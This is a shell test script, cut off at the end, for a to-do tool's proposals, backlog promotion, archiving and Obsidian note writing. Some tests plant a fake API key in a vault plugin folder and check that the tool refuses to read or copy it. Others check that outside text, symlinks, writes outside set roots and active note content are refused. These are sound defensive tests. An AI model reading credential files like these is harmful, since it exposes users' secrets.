says "proposals with one id and other words are two cards, each with its own id" yes '^review-the-docs-for-[0-9a-f]{4}:drop review-the-docs-for-[0-9a-f]{4}:null$'  grp view '[.proposals[] | "\(.id):\(.choice.move)"] | join(" ")'
says "  ... so a click on the id they share is refused" yes '^todo: no proposed move for "review-the-docs-for"$'  grp todo choose review-the-docs-for warm
billing="$(grp view '.proposals[1].id')"
grp todo choose "$billing" warm
says "  ... and choosing the card's own move reuses its date" yes '^drop:null warm:2026-12-14$'  grp sj '[.proposals[] | "\(.choice.move):\(.choice.date)"] | join(" ")'
says "  ... and a click keeps the card's id, so a second click from the same view lands" yes '^exit=0 ice$'  grp sh -c 'python3 "$0" choose "$1" ice --reason "waiting on billing"; printf "exit=%s " "$?"; jq -r ".proposals[1].choice.move" "$TODO_DIR/today.state.json"' "$TODO_PY" "$billing"
proposals \
  "$(prop fix-the-failing-ci-on "Fix the failing CI on draft [#52]($APP/52) for the parser job (~30m)" tomorrow 2026-12-10)" \
  "$(prop post-a-comment-on "Post a comment on the [metrics cleanup]($ISSUE/41) work (~10m)" warm 2026-12-10)" \
  "$(prop fix-ci-on-draft-52 "Fix CI on draft [#52]($APP/52) for the parser job (~20m)" tomorrow 2026-12-11)"
grp todo choose fix-ci-on-draft-52 nextweek >/dev/null
says "a click on the card chooses for every proposal in it" yes '^fix-the-failing-ci-on:nextweek post-a-comment-on:null fix-ci-on-draft-52:nextweek$'  grp sj '[.proposals[] | "\(.id):\(.choice.move)"] | join(" ")'
cp "$FIX/backlog.md" "$WORK/backlog-group.md"
says "apply files the card once"               yes '^filed 1 of 2 proposed moves 1$'  grp sh -c 'printf "%s " "$(python3 "$0" apply --backlog "$1")"; grep -c "draft \[#52\]" "$1"' "$TODO_PY" "$WORK/backlog-group.md"
says "  ... in its newest wording, and forgets every proposal on it" yes '^- \[ \] \[2026-12-14\] Fix CI on draft \[#52\]\(https://git\.example/app/pull/52\) for the parser job \(by: 2026-12-18\) post-a-comment-on$'  grp sh -c 'grep "draft \[#52\]" "$1" | tr "\n" " "; jq -r "[.proposals[].id] | join(\" \")" "$TODO_DIR/today.state.json"' "$TODO_PY" "$WORK/backlog-group.md"
# reworded: Thursday's list proposes for the fix, and Friday's list words it shorter
printf '## Priorities\n- Fix the failing CI on draft [#52](%s/52) for the parser job (~30m)\n' "$APP" | on reworded 2026-12-10 todo write >/dev/null
printf '%s' '[{"id":"fix-the-failing-ci-on","move":"tomorrow"}]' | on reworded 2026-12-10 todo propose
on reworded 2026-12-10 todo wipe
printf '## Priorities\n- Fix CI on draft [#52](%s/52) for the parser job (~20m)\n' "$APP" | on reworded 2026-12-11 todo write >/dev/null
says "Thursday's proposal for the same work does not let wipe drop Friday's item" yes '^todo: "fix-ci-on-draft-52" is unticked and has no proposed move'  on reworded 2026-12-11 todo wipe
printf '%s' '[{"id":"fix-ci-on-draft-52","move":"tomorrow"}]' | on reworded 2026-12-11 todo propose
says "a proposal for the same work in new words keeps the old one, as only the same text replaces" yes '^fix-the-failing-ci-on:2026-12-10 fix-ci-on-draft-52:2026-12-11$'  on reworded 2026-12-11 sj '[.proposals[] | "\(.id):\(.proposed_on)"] | join(" ")'
says "  ... and they show as one card, which lists the day the old one was proposed" yes '^fix-ci-on-draft-52:2026-12-10$'  on reworded 2026-12-11 view '[.proposals[] | "\(.id):\(.also_proposed | join(","))"] | join(" ")'
on reworded 2026-12-11 todo choose fix-ci-on-draft-52 nextweek >/dev/null
on reworded 2026-12-11 todo wipe
printf '## Priorities\n- Fix CI for the parser job on draft [#52](%s/52) (~20m)\n' "$APP" | on reworded 2026-12-12 todo write >/dev/null
printf '%s' '[{"id":"fix-ci-for-the-parser","move":"tomorrow"}]' | on reworded 2026-12-12 todo propose
says "a new proposal never replaces one already chosen" yes '^fix-the-failing-ci-on:nextweek fix-ci-on-draft-52:nextweek fix-ci-for-the-parser:null$'  on reworded 2026-12-12 sj '[.proposals[] | "\(.id):\(.choice.move)"] | join(" ")'
says "  ... nor takes its click: it shows as a card of its own" yes '^fix-ci-on-draft-52:nextweek:2026-12-10 fix-ci-for-the-parser:null:$'  on reworded 2026-12-12 view '[.proposals[] | "\(.id):\(.choice.move):\(.also_proposed | join(","))"] | join(" ")'

# again: Wednesday proposes the fix, Thursday's click chooses this week, and Thursday's /eod proposes the same text again
printf '## Priorities\n- Fix CI on draft [#52](%s/52) (~20m)\n' "$APP" >"$WORK/again.md"
on again 2026-12-09 todo write "$WORK/again.md" >/dev/null
printf '%s' '[{"id":"fix-ci-on-draft-52","move":"tomorrow"}]' | on again 2026-12-09 todo propose
on again 2026-12-09 todo wipe
on again 2026-12-10 todo write "$WORK/again.md" >/dev/null
on again 2026-12-10 todo choose fix-ci-on-draft-52 week >/dev/null
printf '%s' '[{"id":"fix-ci-on-draft-52","move":"tomorrow"}]' | on again 2026-12-10 todo propose
says "a new proposal with the text of a clicked one takes its click" yes '^2026-12-09:week 2026-12-10:week 1$'  on again 2026-12-10 sj '[.proposals[] | "\(.proposed_on):\(.choice.move)"] + [[.proposals[].choice.click] | unique | length | tostring] | join(" ")'
says "  ... so it joins the clicked card, which lists the day it was first proposed" yes '^fix-ci-on-draft-52:week:2026-12-09$'  on again 2026-12-10 view '[.proposals[] | "\(.id):\(.choice.move):\(.also_proposed | join(","))"] | join(" ")'
says "  ... and counts for the wipe, as a move proposed for this list" yes '^wiped$'  on again 2026-12-10 sh -c 'python3 "$0" wipe && echo wiped' "$TODO_PY"
cp "$FIX/backlog.md" "$WORK/backlog-again.md"
says "  ... and apply files the card once and forgets both proposals" yes '^filed 1 of 1 proposed moves 1 0$'  on again 2026-12-11 sh -c 'printf "%s " "$(python3 "$0" apply --backlog "$1")"; printf "%s %s" "$(grep -c "draft \[#52\]" "$1")" "$(jq ".proposals | length" "$TODO_DIR/today.state.json")"' "$TODO_PY" "$WORK/backlog-again.md"

# twin: a click and an unclicked proposal with its text from the same day, as a sidecar from before same-text proposals joined a click
proposals "$(prop fix-ci-on-draft-52 "Fix CI on draft [#52]($APP/52) (~20m)" tomorrow 2026-12-10 | jq -c '.choice = {move: "warm", date: "2026-12-14", by: null, reason: null, click: "c1"}')" "$(prop fix-ci-on-draft-52 "Fix CI on draft [#52]($APP/52) (~20m)" tomorrow 2026-12-10)"
says "two cards with one id, day and text each get an id, the second a longer digest" yes '^fix-ci-on-draft-52-[0-9a-f]{4}:warm fix-ci-on-draft-52-[0-9a-f]{8}:null$'  grp view '[.proposals[] | "\(.id):\(.choice.move)"] | join(" ")'
grp todo choose "$(grp view '.proposals[1].id')" tomorrow >/dev/null
says "  ... and a click on the second chooses for it alone" yes '^warm:c1 tomorrow:[0-9a-f]{12}$'  grp sj '[.proposals[] | "\(.choice.move):\(.choice.click)"] | join(" ")'

# add <json>: one more proposal in $WORK/group, as /eod would add it after a click
add() { jq --argjson p "$1" '.proposals += [$p]' "$WORK/group/today.state.json" >"$WORK/group/next.json" && mv "$WORK/group/next.json" "$WORK/group/today.state.json"; }
# collide: Wednesday's reply on #45 is clicked, then Thursday's reply on #46 gets the same id
proposals "$(prop reply-to-the-review-comments "Reply to the review comments on [#45]($APP/45) (~15m)" tomorrow 2026-12-09)"
grp todo choose reply-to-the-review-comments nextweek >/dev/null
add "$(prop reply-to-the-review-comments "Reply to the review comments on [#46]($APP/46) (~15m)" tomorrow 2026-12-10)"
says "two items with one id show as two cards, each with its own choice" yes '^45:nextweek 46:null$'  grp view '[.proposals[] | "\(.text | capture("#(?<n>[0-9]+)").n):\(.choice.move)"] | join(" ")'
cp "$FIX/backlog.md" "$WORK/backlog-collide.md"
says "  ... and apply files the clicked one and keeps the other" yes '^1 0 46$'  grp sh -c 'python3 "$0" apply --backlog "$1" >/dev/null; printf "%s %s " "$(grep -c "comments on \[#45\]" "$1")" "$(grep -c "comments on \[#46\]" "$1")"; jq -r "[.proposals[].text | capture(\"#(?<n>[0-9]+)\").n] | join(\" \")" "$TODO_DIR/today.state.json"' "$TODO_PY" "$WORK/backlog-collide.md"

# both: #45 is clicked tomorrow and #46 drop, then /eod proposes the two together
proposals "$(prop review-45 "Review [#45]($API/45) (~20m)" tomorrow 2026-12-10)" "$(prop review-46 "Review [#46]($API/46) (~20m)" drop 2026-12-10)"
grp todo choose review-45 tomorrow >/dev/null
grp todo choose review-46 drop >/dev/null
add "$(prop review-45-and-46 "Review [#45]($API/45) and [#46]($API/46) (~30m)" tomorrow 2026-12-11)"
says "a proposal for the work of two clicked cards joins neither" yes '^review-45:tomorrow review-46:drop review-45-and-46:null$'  grp view '[.proposals[] | "\(.id):\(.choice.move)"] | join(" ")'
cp "$FIX/backlog.md" "$WORK/backlog-both.md"
says "  ... so apply files each click and keeps it" yes '^1 review-45-and-46$'  grp sh -c 'python3 "$0" apply --backlog "$1" >/dev/null; printf "%s " "$(grep -c "^- \[ \] \[2026-12-14\] Review \[#45\]" "$1")"; jq -r "[.proposals[].id] | join(\" \")" "$TODO_DIR/today.state.json"' "$TODO_PY" "$WORK/backlog-both.md"
says "  ... and the drop remembers only the wording it was clicked on" yes '^Review \[#46\]\(https://git\.example/api/pull/46\) \(~20m\)$'  jq -r '[.[].text] | join("|")' "$WORK/group/dropped.json"
rm "$WORK/group/dropped.json"

# twice: a click, then an unclicked proposal with the same text clicked to the same move, as a sidecar from before same-text proposals joined a click
proposals "$(prop fix-ci-on-draft-52 "Fix CI on draft [#52]($APP/52) (~20m)" tomorrow 2026-12-10)"
grp todo choose fix-ci-on-draft-52 nextweek >/dev/null
add "$(prop fix-ci-on-draft-52 "Fix CI on draft [#52]($APP/52) (~20m)" tomorrow 2026-12-11)"
grp todo choose "$(grp view '[.proposals[] | select(.choice == null)][0].id')" nextweek >/dev/null
cp "$FIX/backlog.md" "$WORK/backlog-twice.md"
says "two clicks that make the same line file it once, and both are done" yes '^1 0$'  grp sh -c 'python3 "$0" apply --backlog "$1" >/dev/null; printf "%s %s" "$(grep -c "draft \[#52\]" "$1")" "$(jq ".proposals | length" "$TODO_DIR/today.state.json")"' "$TODO_PY" "$WORK/backlog-twice.md"

proposals \
  "$(prop check-the-app-dependency-bumps "Check the app dependency bumps [#61]($APP/61) and [#62]($APP/62) (~15m)" tomorrow 2026-12-10)" \
  "$(prop prepare-the-app-dependency-bumps "Prepare the app dependency bumps [#61]($APP/61) and [#62]($APP/62) for release (~20m)" warm 2026-12-10)"
says "two items on one list are two cards, even for the same work" yes '^check-the-app-dependency-bumps prepare-the-app-dependency-bumps$'  grp view '[.proposals[].id] | join(" ")'

echo "drop: a dropped item is remembered for two weeks, so /daily can leave it out"
proposals \
  "$(prop review-45-and-46 "Review [#45]($API/45) and [#46]($API/46) for the auth hardening batch (~45m)" tomorrow 2026-12-10)" \
  "$(prop review-the-auth-hardening "Review the auth hardening batch [#45]($API/45) [#46]($API/46) (~45m)" tomorrow 2026-12-11)"
grp todo choose review-the-auth-hardening drop
says "choosing drop remembers the work for two weeks" yes '^2026-12-11 2026-12-25 https://git.example/api/pull/45,https://git.example/api/pull/46 auth,batch,hardening,review$'  jq -r '.[] | "\(.day) \(.expires) \(.links | join(",")) \(.words | join(","))"' "$WORK/group/dropped.json"
says "  ... in a file only you can read" yes '^600$'  stat -f %Lp "$WORK/group/dropped.json"
says "dropped lists what is remembered" yes '^Review the auth hardening batch \[#45\]\(https://git\.example/api/pull/45\) \[#46\]\(https://git\.example/api/pull/46\) \(~45m\) 2026-12-11$'  grp sh -c 'python3 "$0" dropped | jq -r ".[] | \"\(.text) \(.day)\""' "$TODO_PY"
says "  ... until it expires, 14 days after the drop" yes '^1 0$'  grp sh -c 'printf "%s %s" "$(TODO_TODAY=2026-12-24 python3 "$0" dropped | jq length)" "$(TODO_TODAY=2026-12-25 python3 "$0" dropped | jq length)"' "$TODO_PY"
says "match finds dropped work in new words, and misses other work and unlinked words" yes '^2026-12-11 null null$'  grp sh -c 'python3 "$0" match "Re-review [#45]($1/45) and [#46]($1/46) for the auth hardening batch (~20m)" "Review [#47]($1/47) for the auth hardening batch (~30m)" "Review the auth hardening batch (~45m)" | jq -r "[.[].dropped_on | tostring] | join(\" \")"' "$TODO_PY" "$API"
printf '## Priorities\n\n- [ ] Re-review [#45](%s/45) and [#46](%s/46) for the auth hardening batch (~20m)\n- Review [#47](%s/47) for the auth hardening batch (~30m) <!-- id:review-47 -->\n' "$API" "$API" "$API" >"$WORK/candidates.md"
says "  ... and reads the items of a draft from a file" yes '^2026-12-11:Re-review null:Review$'  grp sh -c 'python3 "$0" match --file "$1" | jq -r "[.[] | \"\(.dropped_on):\(.text | split(\" \")[0])\(.text | if test(\"<!--\") then \" marker\" else \"\" end)\"] | join(\" \")"' "$TODO_PY" "$WORK/candidates.md"
says "  ... but takes no item text as arguments in a run, where titles come from outside" yes '^todo: will not take item text as arguments with TODO_SCRATCH set, give a file inside it$'  grp env TODO_SCRATCH="$WORK" python3 "$TODO_PY" match "Review [#47]($API/47) (~30m)"
mkdir -p "$WORK/match-scratch"
says "  ... nor a file outside TODO_SCRATCH"     yes '^todo: will not read outside TODO_SCRATCH: .*/candidates\.md$'  grp env TODO_SCRATCH="$WORK/match-scratch" python3 "$TODO_PY" match --file "$WORK/candidates.md"
says "/daily keeps what promote pulled out of the dropped check, as the backlog scheduled it" yes '^1$'  grep -cF 'leaving out the items `promote` printed' "$HERE/../../../commands/daily.md"
grp todo choose review-the-auth-hardening nextweek
says "another move on the card forgets the drop" yes '^\[\]$'  grp sh -c 'python3 "$0" dropped | jq -c .' "$TODO_PY"
printf '{}\n' >"$WORK/group/dropped.json"
says "a drops file that is not a list of drops is refused, not read as none" yes 'todo: .*/dropped.json is not a list of drops; move it aside'  grp todo dropped
says "  ... and the card keeps its last choice, as a drop cannot be remembered" yes '^nextweek$'  grp sh -c 'python3 "$0" choose review-the-auth-hardening drop 2>/dev/null; jq -r "[.proposals[].choice.move] | unique | join(\",\")" "$TODO_DIR/today.state.json"' "$TODO_PY"
# baddrop <jq edit>: a drops file holding one drop, made bad by the edit
baddrop() { jq -n '[{text: "Review [#45]", links: ["https://git.example/api/pull/45"], words: ["review"], day: "2026-12-11", expires: "2026-12-25"}]' | jq "map($1)" >"$WORK/group/dropped.json"; }
# oneline <cmd...>: the number of lines the command printed, then its output
oneline() { local out; out="$("$@" 2>&1)"; printf '%s lines: %s' "$(printf '%s\n' "$out" | wc -l | tr -d ' ')" "$out"; }
for edit in 'del(.day)' '.links = [["x"]]' '.words = [1]' '.text = null' '.day = "20261211"' '.expires = "9999-12-31"' '.expires = "2026-12-10"'; do
  baddrop "$edit"
  says "a drop with $edit is refused in one line" yes '^1 lines: todo: .*/dropped\.json is not a list of drops; move it aside'  grp oneline python3 "$TODO_PY" match "Review [#45]($API/45) (~20m)"
done
says "  ... and so is a click while it is there" yes '^1 lines: todo: .*/dropped\.json is not a list of drops; move it aside'  grp oneline python3 "$TODO_PY" choose review-the-auth-hardening tomorrow

echo "promote: /daily pulls due Scheduled items and spawns due Recurring ones, and touches nothing else"
cp "$FIX/backlog-promote.md" "$WORK/promote.md"
TODO_DIR="$WORK/promote" todo promote --backlog "$WORK/promote.md" >"$WORK/promoted.json"
says "due and overdue Scheduled items are printed with their dates, keeping a due tag" yes '^2026-12-01 Chase the overdue vendor invoice\|2026-12-07 Renew the staging certificate \(due: 2026-12-07\)\|2026-12-05 Trailing spaces stay out of the text$'  jq -r '[.scheduled[] | "\(.date) \(.text)"] | join("|")' "$WORK/promoted.json"
says "  ... but a due item with lines indented under it stays, printed apart" yes '^\[\{"date":"2026-12-06","text":"Draft the incident review"\}\]$'  jq -c .held "$WORK/promoted.json"
printf '%s\n' '## 🗓 Scheduled' '- [ ] [2026-12-01] Plan the launch' '' '  - Book the hall' '- [ ] [2026-12-02] Pay the invoice' >"$WORK/gap.md"
TODO_DIR="$WORK/gap" todo promote --backlog "$WORK/gap.md" >"$WORK/gap.json"
says "  ... even with a blank line between them" yes '^\[\[\{"date":"2026-12-01","text":"Plan the launch"\}\],\["2026-12-02"\]\]$'  jq -c '[.held, [.scheduled[].date]]' "$WORK/gap.json"
says "  ... and nothing else"                  yes '^\["date","text"\]$'  jq -c '[.scheduled[] | keys] | add | unique' "$WORK/promoted.json"
says "due Recurring items are printed: daily, weekly, monthly and a weekday" yes '^daily Clear the review queue\|weekly Groom the backlog\|monthly Rotate the API keys\|mon Plan the week$'  jq -r '[.recurring[] | "\(.every) \(.text)"] | join("|")' "$WORK/promoted.json"
says "the backlog loses only the printed lines and changes only their (last:) dates, byte for byte" yes '^same$'  sh -c 'cmp "$0" "$1" && echo same' "$FIX/backlog-promoted.md" "$WORK/promote.md"
TODO_DIR="$WORK/promote" todo promote --backlog "$WORK/promote.md" >"$WORK/promoted-again.json"
says "a second promote the same day prints what the first pulled" yes '^same$'  sh -c 'cmp "$0" "$1" && echo same' "$WORK/promoted.json" "$WORK/promoted-again.json"
says "  ... and changes nothing"               yes '^same$'  sh -c 'cmp "$0" "$1" && echo same' "$FIX/backlog-promoted.md" "$WORK/promote.md"
awk '{printf "%s\r\n", $0}' "$FIX/backlog-promote.md" >"$WORK/promote-crlf.md"
awk '{printf "%s\r\n", $0}' "$FIX/backlog-promoted.md" >"$WORK/promoted-crlf.md"
TODO_DIR="$WORK/promote-crlf" todo promote --backlog "$WORK/promote-crlf.md" >/dev/null
says "a backlog with CRLF line ends keeps them" yes '^same$'  sh -c 'cmp "$0" "$1" && echo same' "$WORK/promoted-crlf.md" "$WORK/promote-crlf.md"
ln -s "$WORK/promote.md" "$WORK/promote-link.md"
says "a symlinked backlog is refused"           yes '^todo: will not replace a symlink: .*/promote-link\.md$'  todo promote --backlog "$WORK/promote-link.md"
says "with TODO_BACKLOG set, another file is refused" yes '^todo: will touch only TODO_BACKLOG, not .*/promote\.md$'  env TODO_BACKLOG="$WORK/backlog.md" python3 "$TODO_PY" promote --backlog "$WORK/promote.md"
says "an unknown promote flag is refused"       yes '^todo: usage: promote --backlog PATH$'  todo promote --file "$WORK/promote.md"
# retry: Monday's promote pulls items, then the daily fails before it writes the list
cp "$FIX/backlog-promote.md" "$WORK/retry.md"
retry() { TODO_DIR="$WORK/retry" "$@"; }
retry todo promote --backlog "$WORK/retry.md" >/dev/null
retry env TODO_TODAY=2026-12-08 python3 "$TODO_PY" promote --backlog "$WORK/retry.md" >"$WORK/retry.json"
says "a promote the next day still prints what a daily that never wrote its list pulled" yes '^2026-12-01 Chase the overdue vendor invoice\|2026-12-07 Renew the staging certificate \(due: 2026-12-07\)\|2026-12-05 Trailing spaces stay out of the text\|2026-12-08 Book the offsite room$'  jq -r '[.scheduled[] | "\(.date) \(.text)"] | join("|")' "$WORK/retry.json"
retry env TODO_TODAY=2026-12-08 python3 "$TODO_PY" write "$FIX/draft-day.md" >/dev/null
retry env TODO_TODAY=2026-12-09 python3 "$TODO_PY" promote --backlog "$WORK/retry.md" >"$WORK/retry.json"
says "  ... until a daily writes its list"     yes '^0$'  jq '.scheduled | length' "$WORK/retry.json"
# midnight: the promote runs just before midnight, the list is written just after
cp "$FIX/backlog-promote.md" "$WORK/midnight.md"
midnight() { TODO_DIR="$WORK/midnight" TODO_RUN_ID=run-1 "$@"; }
midnight todo promote --backlog "$WORK/midnight.md" >/dev/null
midnight env TODO_TODAY=2026-12-08 python3 "$TODO_PY" write "$FIX/draft-day.md" >/dev/null
midnight env TODO_TODAY=2026-12-09 python3 "$TODO_PY" promote --backlog "$WORK/midnight.md" >"$WORK/midnight.json"
says "a list written the day after a promote, in the same run, counts as its plan" yes '^2026-12-08$'  jq -r '[.scheduled[].date] | join(" ")' "$WORK/midnight.json"
# early: Monday's run pulls items and fails; on Tuesday a list is written before Tuesday's promote
cp "$FIX/backlog-promote.md" "$WORK/nextday.md"
nextday() { TODO_DIR="$WORK/nextday" "$@"; }
nextday env TODO_RUN_ID=run-1 python3 "$TODO_PY" promote --backlog "$WORK/nextday.md" >/dev/null
nextday env TODO_TODAY=2026-12-08 python3 "$TODO_PY" write "$FIX/draft-day.md" >/dev/null
nextday env TODO_TODAY=2026-12-08 TODO_RUN_ID=run-2 python3 "$TODO_PY" promote --backlog "$WORK/nextday.md" >"$WORK/nextday.json"
says "  ... but a list another run writes the next day does not" yes '^2026-12-01 2026-12-07 2026-12-05 2026-12-08$'  jq -r '[.scheduled[].date] | join(" ")' "$WORK/nextday.json"
cp "$FIX/backlog-promote.md" "$WORK/straddle.md"
straddle() { TODO_DIR="$WORK/straddle" "$@"; }
straddle env TODO_RUN_ID=run-1 python3 "$TODO_PY" promote --backlog "$WORK/straddle.md" >/dev/null
straddle env TODO_TODAY=2026-12-08 TODO_RUN_ID=run-1 python3 "$TODO_PY" write "$FIX/draft-day.md" >/dev/null
straddle env TODO_TODAY=2026-12-08 TODO_RUN_ID=run-2 python3 "$TODO_PY" promote --backlog "$WORK/straddle.md" >"$WORK/straddle.json"
says "a list written just after midnight counts for that day, so a later run that day plans its items again" yes '^2026-12-01 2026-12-07 2026-12-05 2026-12-08$'  jq -r '[.scheduled[].date] | join(" ")' "$WORK/straddle.json"

echo "archive: the next /daily keeps the last list, and the ticks /eod never read"
fresh
TODO_TODAY=2026-12-04 todo write "$FIX/draft-day.md" >/dev/null
TODO_TODAY=2026-12-04 todo tick pr-12 >/dev/null
printf '%s\n' "${moves/\"week\"/\"nextweek\"}" | TODO_TODAY=2026-12-04 todo propose
todo archive >"$WORK/archived.json"
says "a list from an earlier day moves to archive/<its day>" yes '^<!-- todo v1 date:2026-12-04 -->$'  head -1 "$TODO_DIR/archive/2026-12-04/today.md"
says "the live state starts today with no ticks, and keeps the proposals the next apply files" yes '^2026-12-07 0 3$'  sj '"\(.date) \(.ticks | length) \(.proposals | length)"'
says "  ... with its ticks as they were"          yes '^2026-12-04 pr-12$'  jq -r '"\(.date) \(.ticks | keys | join(" "))"' "$TODO_DIR/archive/2026-12-04/today.state.json"
says "  ... and prints the ticks /eod never read, once each, with no estimate" yes '^\["Review PR #12 for the parser fix"\]$'  jq -c .unread_ticks "$WORK/archived.json"

# A Friday list the eod run ticked, then failed before it proposed a move or wiped.
fresh
TODO_TODAY=2026-12-04 todo write "$FIX/draft-day.md" >/dev/null
TODO_TODAY=2026-12-04 todo tick pr-12 >/dev/null
TODO_TODAY=2026-12-04 TODO_RUN=eod python3 "$TODO_PY" tick notes
todo archive >"$WORK/archived.json"
says "a tick the eod run made is not reported done" yes '^\["Review PR #12 for the parser fix"\]$'  jq -c .unread_ticks "$WORK/archived.json"
says "  ... but apart, so the daily plans it again" yes '^\["Ship the release notes draft"\]$'  jq -c .run_ticks "$WORK/archived.json"
says "  ... and the items nobody ticked or moved, outside the Radar, apart too" yes '^\["Reply to the design thread","Run the flaky-spec bisect on the CI branch"\]$'  jq -c .unticked "$WORK/archived.json"

# eodran: the same Friday, read and wiped by /eod before the archive
fresh
TODO_TODAY=2026-12-04 todo write "$FIX/draft-day.md" >/dev/null
TODO_TODAY=2026-12-04 todo tick pr-12 >/dev/null
printf '%s\n' "${moves/\"week\"/\"nextweek\"}" | TODO_TODAY=2026-12-04 todo propose
TODO_TODAY=2026-12-04 todo wipe
todo archive >"$WORK/archived.json"
says "after /eod read the list, the archive keeps its state and finds no unread ticks" yes '^2026-12-04 \[\] 3$'  sh -c 'jq -r "\"\(.date) \(.unread_ticks + .unticked | tojson)\"" "$0" | tr "\n" " "; jq -r ".proposals | length" "$1"' "$WORK/archived.json" "$TODO_DIR/archive/2026-12-04/today.state.json"

says "an unknown archive flag is refused"     yes '^todo: usage: archive \[--keep\]$'  todo archive --kept
says "a second archive the same morning finds nothing to move" yes '^\{"date": null, "folder": null, "list": false, "unread_ticks": \[\], "run_ticks": \[\], "unticked": \[\]\}$'  todo archive
mkdir -p "$TODO_DIR/archive/2026-11-23" "$TODO_DIR/archive/2026-11-23-2" "$TODO_DIR/archive/2026-11-24" "$TODO_DIR/archive/2026-11-24-2" "$TODO_DIR/archive/keep-me"
todo archive >/dev/null
says "archive keeps today and the 13 days before it, second lists too" yes '^2026-11-24 2026-11-24-2 2026-12-04 keep-me$'  sh -c 'ls "$0" | tr "\n" " " | sed "s/ \$//"' "$TODO_DIR/archive"

# twice: Friday gets a second list after /eod wiped the first, then a third that nothing wipes
twice() { TODO_DIR="$WORK/twice" TODO_TODAY=2026-12-04 "$@"; }
twice todo write "$FIX/draft-day.md" >/dev/null
twice todo wipe --force
printf '## Priorities\n- Water the plants (~5m)\n' | twice todo write >/dev/null
twice todo wipe --force
printf '## Priorities\n- Feed the cat (~5m)\n' | twice todo write >/dev/null
TODO_DIR="$WORK/twice" todo archive >"$WORK/twice.json"
says "a second list the same day is archived beside the first, not over it" yes '^9 1 1$'  sh -c 'for d in "" -2 -3; do grep -c "^- \[ \]" "$0/2026-12-04$d/today.md"; done | paste -sd" " -' "$WORK/twice/archive"
says "  ... and the next morning's archive names the folder it used" yes '/archive/2026-12-04-3$'  jq -r .folder "$WORK/twice.json"

echo "note-put: the daily note is replaced whole, and never loses a line"
note="$WORK/vault/2026-12-07.md"
printf '# Monday\n\n## Plan\n- [ ] Review PR 12\n' > "$WORK/draft-note.md"
todo note-put "$WORK/draft-note.md" "$note" >/dev/null
says "a new note is written"                   yes '^- \[ \] Review PR 12$'  cat "$note"
printf '# Monday\n\n## Plan\n- [ ] Review PR 12\n- Call the vendor at 3\n' > "$note"
printf '# Monday\n\n## Plan\n- [ ] Review PR 12\n- [ ] Rebase the parser branch\n' > "$WORK/draft-note.md"
says "a draft that drops a line of the note is refused" yes '^todo: the new note drops a line already there: - Call the vendor at 3$'  todo note-put "$WORK/draft-note.md" "$note"
says "  ... and the note is unchanged"         yes '^- Call the vendor at 3$'  cat "$note"
printf '# Monday\n\n## Plan\n- [x] Review PR 12\n- Call the vendor at 3\n' > "$WORK/draft-note.md"
chmod 640 "$note"
todo note-put "$WORK/draft-note.md" "$note" >/dev/null
says "ticking a box in the note is allowed"    yes '^- \[x\] Review PR 12$'  cat "$note"
says "  ... and the note keeps its mode"       yes '^640$'  stat -f %Lp "$note"
(umask 022; todo note-put "$WORK/draft-note.md" "$WORK/vault/new-note.md" >/dev/null)
says "a new note gets the mode the umask gives" yes '^644$'  stat -f %Lp "$WORK/vault/new-note.md"
(umask 022; TODO_DIR="$WORK/private/todo" todo write "$FIX/draft-day.md" >/dev/null)
says "a new list and its state are private, whatever the umask" yes '^600 600$'  sh -c 'stat -f %Lp -- "$@" | paste -sd" " -' sh "$WORK/private/todo/today.md" "$WORK/private/todo/today.state.json"
says "  ... in a todo folder only you can open" yes '^700$'  stat -f %Lp "$WORK/private/todo"
chmod 640 "$WORK/private/todo/today.md"
(umask 022; TODO_DIR="$WORK/private/todo" todo write "$FIX/draft-day.md" >/dev/null)
says "  ... and a list written again keeps its mode" yes '^640$'  stat -f %Lp "$WORK/private/todo/today.md"
printf '# Tuesday\n\n## Notes\n-\n\n## Wins\n- [ ] \n' > "$note"
printf '# Tuesday\n\n## Notes\n- Paired on the parser\n\n## Wins\n- Shipped the fix\n' > "$WORK/draft-note.md"
says "empty template bullets may be filled in" yes '^exit=0$'  sh -c 'python3 "$0" note-put "$1" "$2" >/dev/null; echo "exit=$?"' "$TODO_PY" "$WORK/draft-note.md" "$note"
says "with TODO_WRITE_ROOT set, a note outside it is refused" yes '^todo: will not write outside TODO_WRITE_ROOT: '  env TODO_WRITE_ROOT="$WORK/sandbox" python3 "$TODO_PY" note-put "$WORK/draft-note.md" "$note"
mkdir -p "$WORK/vault/.obsidian/plugins/sync"; echo "api-key" >"$WORK/vault/.obsidian/plugins/sync/data.json"
says "note-put never reads the vault's settings folder, where plugins keep keys" yes '^todo: will not touch the vault.s \.obsidian folder: .*/vault/\.obsidian/plugins/sync/data\.json$'  todo note-put "$WORK/vault/.obsidian/plugins/sync/data.json" "$WORK/vault/fresh-note.md"
says "  ... so no note gets the key"           yes '^absent$'  sh -c '[ -e "$0" ] && echo present || echo absent' "$WORK/vault/fresh-note.md"
says "  ... nor writes it"                     yes '^todo: will not touch the vault.s \.obsidian folder: .*/vault/\.obsidian/app\.json$'  todo note-put "$WORK/draft-note.md" "$WORK/vault/.obsidian/app.json"
says "  ... and the settings file is as it was" yes '^absent$'  sh -c '[ -e "$0" ] && echo present || echo absent' "$WORK/vault/.obsidian/app.json"
cp "$note" "$WORK/note-target.md"; ln -s "$WORK/note-target.md" "$WORK/vault/linked-note.md"
says "note-put refuses a note that is a symlink, rather than replace the link with a file" yes '^todo: will not replace a symlink: .*/vault/linked-note\.md$'  todo note-put "$WORK/draft-note.md" "$WORK/vault/linked-note.md"
says "  ... and the link stays a link"         yes '^link$'  sh -c '[ -L "$0" ] && echo link' "$WORK/vault/linked-note.md"
mkdir -p "$TODO_DIR"; rm -f "$WORK/held" "$WORK/released"
python3 -c 'import fcntl, sys, time; f = open(sys.argv[1], "w"); fcntl.flock(f, fcntl.LOCK_EX); open(sys.argv[2], "w").close(); time.sleep(1); open(sys.argv[3], "w").close()' "$TODO_DIR/today.state.json.lock" "$WORK/held" "$WORK/released" &
holder=$!
for _ in $(seq 50); do [ -e "$WORK/held" ] && break; sleep 0.1; done
todo note-put "$WORK/draft-note.md" "$note" >/dev/null
says "note-put reads and replaces the note under todo.py's lock" yes '^released$'  sh -c '[ -e "$0" ] && echo released' "$WORK/released"
wait "$holder"

echo "note-put: a new note adds nothing Obsidian would run or load"
Q="todo: the new note adds a line Obsidian would run or load, so $HINT"
printf '# Monday\n\n## Plan\n- [ ] Review PR 12\n' > "$note"
# active LINE: note-put a draft that keeps the four-line note and adds LINE
active() {
  printf '# Monday\n\n## Plan\n- [ ] Review PR 12\n' >"$note"
